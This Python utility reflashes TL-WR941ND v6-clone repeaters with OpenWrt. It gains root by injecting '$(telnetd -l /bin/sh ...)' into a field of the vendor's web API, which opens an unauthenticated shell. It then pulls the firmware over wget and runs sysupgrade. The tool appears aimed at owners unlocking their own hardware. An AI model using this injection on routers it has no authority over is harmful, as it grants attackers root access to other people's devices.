#!/usr/bin/env python3
"""
Flash helper for the M-95A (TP-Link TL-WR941ND v6 clone) AliExpress repeater family.

The script caches the OpenWrt 18.06.9 ar71xx/tiny sysupgrade image locally,
verifies its SHA256, then uses the vendor HTTP API on 192.168.11.1 to launch
a temporary telnet shell, copies the cached image to the router, and runs
sysupgrade -n from that shell.

This is intentionally self-contained and dependency-free.
"""

from __future__ import annotations

import argparse
import contextlib
import functools
import hashlib
import http.server
import logging
from pathlib import Path
import random
import shutil
import socket
import socketserver
import sys
import threading
import time
import urllib.error
import urllib.request


DEFAULT_ROUTER_IP = "192.168.11.1"
DEFAULT_SHELL_PORT = 2323
DEFAULT_HTTP_PORT = 8000
DEFAULT_FIRMWARE_URL = (
    "https://downloads.openwrt.org/releases/18.06.9/targets/ar71xx/tiny/"
    "openwrt-18.06.9-ar71xx-tiny-tl-wr941nd-v6-squashfs-sysupgrade.bin"
)
DEFAULT_SHA256_URL = (
    "https://downloads.openwrt.org/releases/18.06.9/targets/ar71xx/tiny/sha256sums"
)
DEFAULT_IMAGE_NAME = "openwrt-18.06.9-ar71xx-tiny-tl-wr941nd-v6-squashfs-sysupgrade.bin"
DEFAULT_EXPECTED_SHA256 = "5882cbd8731d5b0a6cdf6f8dca453212d894ba9d4c8398a66193882b6e0e6b30"
DEFAULT_CACHE_DIR = Path.home() / ".cache" / "flash_openwrt_wr941"


LOG = logging.getLogger("flash_openwrt_wr941")


class FlashError(RuntimeError):
    pass


class QuietHTTPRequestHandler(http.server.SimpleHTTPRequestHandler):
    def log_message(self, format, *args):  # noqa: A003
        LOG.debug("http-server: " + format, *args)


class ThreadingHTTPServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def setup_logging(verbosity: int) -> None:
    level = logging.WARNING
    if verbosity == 1:
        level = logging.INFO
    elif verbosity >= 2:
        level = logging.DEBUG
    logging.basicConfig(level=level, format="%(levelname)s: %(message)s")


def sha256_file(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as f:
        for chunk in iter(lambda: f.read(1024 * 1024), b""):
            h.update(chunk)
    return h.hexdigest()


def read_text_url(url: str, timeout: float = 15.0) -> str:
    req = urllib.request.Request(url, headers={"User-Agent": "flash_openwrt_wr941/1.0"})
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        data = resp.read()
    return data.decode("utf-8", errors="replace")


def download_url(url: str, dest: Path, timeout: float = 30.0) -> None:
    dest.parent.mkdir(parents=True, exist_ok=True)
    tmp = dest.with_suffix(dest.suffix + ".tmp")
    req = urllib.request.Request(url, headers={"User-Agent": "flash_openwrt_wr941/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp, tmp.open("wb") as f:
            shutil.copyfileobj(resp, f)
        tmp.replace(dest)
    except Exception:
        with contextlib.suppress(FileNotFoundError):
            tmp.unlink()
        raise


def parse_sha256sums(text: str, filename: str) -> str | None:
    for line in text.splitlines():
        line = line.strip()
        if not line:
            continue
        parts = line.split()
        if len(parts) < 2:
            continue
        digest = parts[0]
        entry = parts[-1].lstrip("*")
        if entry == filename:
            return digest
    return None


def ensure_cached_file(url: str, cache_path: Path, timeout: float = 30.0) -> Path:
    if cache_path.exists():
        LOG.info("Using cached %s", cache_path.name)
        return cache_path
    LOG.info("Downloading %s", url)
    download_url(url, cache_path, timeout=timeout)
    return cache_path


def ensure_firmware(cache_dir: Path, firmware_url: str, sha256_url: str, image_name: str, expected_sha256: str) -> Path:
    cache_dir.mkdir(parents=True, exist_ok=True)
    firmware_path = cache_dir / image_name
    sha_path = cache_dir / "sha256sums"

    sha_text = None
    sha_digest = None
    if sha_path.exists():
        sha_text = sha_path.read_text(encoding="utf-8", errors="replace")
        sha_digest = parse_sha256sums(sha_text, image_name)

    if sha_digest is None:
        try:
            LOG.info("Fetching sha256sums from %s", sha256_url)
            sha_text = read_text_url(sha256_url)
            sha_path.write_text(sha_text, encoding="utf-8")
            sha_digest = parse_sha256sums(sha_text, image_name)
        except Exception as exc:
            LOG.warning("Could not fetch sha256sums: %s", exc)

    if sha_digest is None:
        sha_digest = expected_sha256
        LOG.info("Using embedded checksum fallback for %s", image_name)

    if not firmware_path.exists():
        LOG.info("Downloading firmware image %s", firmware_url)
        download_url(firmware_url, firmware_path)
    else:
        LOG.info("Using cached firmware image %s", firmware_path)

    actual = sha256_file(firmware_path)
    if actual != sha_digest:
        raise FlashError(
            f"checksum mismatch for {firmware_path.name}: got {actual}, expected {sha_digest}"
        )

    LOG.info("Verified checksum %s", actual)
    return firmware_path


def detect_host_ip(router_ip: str) -> str:
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.connect((router_ip, 1))
        return sock.getsockname()[0]


def port_open(host: str, port: int, timeout: float = 1.0) -> bool:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.settimeout(timeout)
        return sock.connect_ex((host, port)) == 0


def wait_for_port(host: str, port: int, timeout: float = 120.0, interval: float = 1.0) -> None:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if port_open(host, port):
            return
        time.sleep(interval)
    raise FlashError(f"timed out waiting for {host}:{port}")


def start_local_http_server(directory: Path, bind_host: str, port: int) -> tuple[ThreadingHTTPServer, threading.Thread]:
    handler = functools.partial(QuietHTTPRequestHandler, directory=str(directory))
    server = ThreadingHTTPServer((bind_host, port), handler)
    thread = threading.Thread(target=server.serve_forever, name="firmware-http", daemon=True)
    thread.start()
    return server, thread


def stop_local_http_server(server: ThreadingHTTPServer | None) -> None:
    if server is not None:
        server.shutdown()
        server.server_close()


def post_form(router_ip: str, query: str, body: str, timeout: float = 15.0) -> str:
    url = f"http://{router_ip}/protocol.csp?{query}"
    data = body.encode("utf-8")
    headers = {
        "Referer": f"http://{router_ip}/",
        "Origin": f"http://{router_ip}",
        "X-Requested-With": "XMLHttpRequest",
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "Accept": "application/json, text/javascript, */*; q=0.01",
        "User-Agent": "Mozilla/5.0",
    }
    req = urllib.request.Request(url, data=data, headers=headers, method="POST")
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return resp.read().decode("utf-8", errors="replace")


def exploit_launch_shell(router_ip: str, shell_port: int, timeout: float = 15.0) -> str:
    # This is the vendor-side payload observed in the session. The injected
    # command starts a temporary telnetd that drops straight into /bin/sh.
    body = (
        "fname=net&opt=wisp_conf&function=set&ssid=home-guest&channel=6"
        "&security=WPA2PSK&enc=AES&key=homehome&bssid=A0:36:BC:1C:29:91"
        f"&extap2g=Net;$(telnetd -l /bin/sh -p {shell_port})"
        "&extap2gkey=homehome&hssid=0&enablebridge=0"
    )
    query = f"math={random.random():.16f}"
    LOG.info("Launching temporary shell on port %d", shell_port)
    return post_form(router_ip, query, body, timeout=timeout)


def run_telnet_shell_command(host: str, port: int, command: str, expect_prompt: bool = True, timeout: float = 20.0) -> str:
    prompt = b"/ # "
    output = bytearray()
    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.settimeout(0.5)

        def pump_until_idle() -> None:
            while True:
                try:
                    chunk = sock.recv(4096)
                except socket.timeout:
                    break
                if not chunk:
                    break
                output.extend(chunk)
                if expect_prompt and prompt in output:
                    break

        pump_until_idle()
        sock.sendall(command.encode("utf-8") + b"\n")
        if expect_prompt:
            deadline = time.monotonic() + timeout
            while time.monotonic() < deadline:
                try:
                    chunk = sock.recv(4096)
                except socket.timeout:
                    continue
                if not chunk:
                    break
                output.extend(chunk)
                if prompt in output:
                    break
        else:
            deadline = time.monotonic() + timeout
            while True:
                if time.monotonic() >= deadline:
                    break
                try:
                    chunk = sock.recv(4096)
                except socket.timeout:
                    continue
                if not chunk:
                    break
                output.extend(chunk)
    return output.decode("utf-8", errors="replace")


def ensure_shell(router_ip: str, shell_port: int) -> None:
    if port_open(router_ip, shell_port):
        return
    response = exploit_launch_shell(router_ip, shell_port)
    LOG.info("Exploit response: %s", response.strip())
    wait_for_port(router_ip, shell_port, timeout=60.0, interval=1.0)


def push_firmware_and_flash(
    router_ip: str,
    host_ip: str,
    http_port: int,
    shell_port: int,
    firmware_path: Path,
    flash: bool,
    dry_run: bool,
) -> None:
    server = None
    try:
        server, _ = start_local_http_server(firmware_path.parent, "0.0.0.0", http_port)
        LOG.info("Serving cached firmware on http://%s:%d/%s", host_ip, http_port, firmware_path.name)
        ensure_shell(router_ip, shell_port)

        wget_cmd = (
            f"wget -O /tmp/{firmware_path.name} "
            f"http://{host_ip}:{http_port}/{firmware_path.name}"
        )
        LOG.info("Copying firmware to router /tmp")
        print(run_telnet_shell_command(router_ip, shell_port, wget_cmd, expect_prompt=True))

        if dry_run:
            LOG.info("Running sysupgrade test mode")
            print(run_telnet_shell_command(router_ip, shell_port, f"sysupgrade -T /tmp/{firmware_path.name}", expect_prompt=True))
            LOG.info("Dry run complete; not flashing")
            return

        if not flash:
            raise FlashError("flash disabled; pass --flash to perform the actual upgrade")

        LOG.warning("Starting firmware flash. The router will reboot and the shell will close.")
        print(run_telnet_shell_command(router_ip, shell_port, f"sysupgrade -n /tmp/{firmware_path.name}", expect_prompt=False))
    finally:
        stop_local_http_server(server)


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description="Cache and flash OpenWrt 18.06.9 on TL-WR941ND v6-class devices.",
    )
    p.add_argument("--router-ip", default=DEFAULT_ROUTER_IP, help="Router IP to target (default: %(default)s)")
    p.add_argument("--host-ip", default="auto", help="Host IP advertised to the router, or 'auto' (default: auto)")
    p.add_argument("--cache-dir", default=str(DEFAULT_CACHE_DIR), help="Firmware cache directory")
    p.add_argument("--firmware-url", default=DEFAULT_FIRMWARE_URL, help="Firmware download URL")
    p.add_argument("--sha256-url", default=DEFAULT_SHA256_URL, help="sha256sums download URL")
    p.add_argument("--image-name", default=DEFAULT_IMAGE_NAME, help="Cached firmware filename")
    p.add_argument("--expected-sha256", default=DEFAULT_EXPECTED_SHA256, help="Fallback checksum if sha256sums cannot be fetched")
    p.add_argument("--http-port", type=int, default=DEFAULT_HTTP_PORT, help="Local HTTP server port")
    p.add_argument("--shell-port", type=int, default=DEFAULT_SHELL_PORT, help="Temporary telnet shell port")
    p.add_argument("--download-only", action="store_true", help="Only cache and verify the firmware")
    p.add_argument("--test", action="store_true", help="Run the full transfer and sysupgrade -T test only")
    p.add_argument("--flash", action="store_true", help="Perform the actual sysupgrade -n flash")
    p.add_argument("-v", "--verbose", action="count", default=0, help="Increase logging verbosity")
    return p


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    setup_logging(args.verbose)

    selected_modes = sum(bool(x) for x in (args.download_only, args.test, args.flash))
    if selected_modes != 1:
        parser.error("pick exactly one mode: --download-only, --test, or --flash")

    cache_dir = Path(args.cache_dir).expanduser().resolve()
    firmware_path = ensure_firmware(
        cache_dir=cache_dir,
        firmware_url=args.firmware_url,
        sha256_url=args.sha256_url,
        image_name=args.image_name,
        expected_sha256=args.expected_sha256,
    )

    if args.download_only:
        print(f"Cached firmware: {firmware_path}")
        print(f"SHA256: {sha256_file(firmware_path)}")
        return 0

    router_ip = args.router_ip
    host_ip = detect_host_ip(router_ip) if args.host_ip == "auto" else args.host_ip
    LOG.info("Using host IP %s for router downloads", host_ip)

    if not port_open(router_ip, 80):
        raise FlashError(f"{router_ip}:80 is not reachable")

    push_firmware_and_flash(
        router_ip=router_ip,
        host_ip=host_ip,
        http_port=args.http_port,
        shell_port=args.shell_port,
        firmware_path=firmware_path,
        flash=args.flash,
        dry_run=args.test,
    )

    if args.test:
        print("Dry run complete. No flash was performed.")
        return 0

    print()
    print("If the flash completed, set your host NIC to 192.168.1.2/24 and browse to http://192.168.1.1/")
    print("SSH uses the older rsa host key algorithm on this image:")
    print("  ssh -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa root@192.168.1.1")
    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except KeyboardInterrupt:
        raise SystemExit(130)
    except FlashError as exc:
        LOG.error("%s", exc)
        raise SystemExit(1)
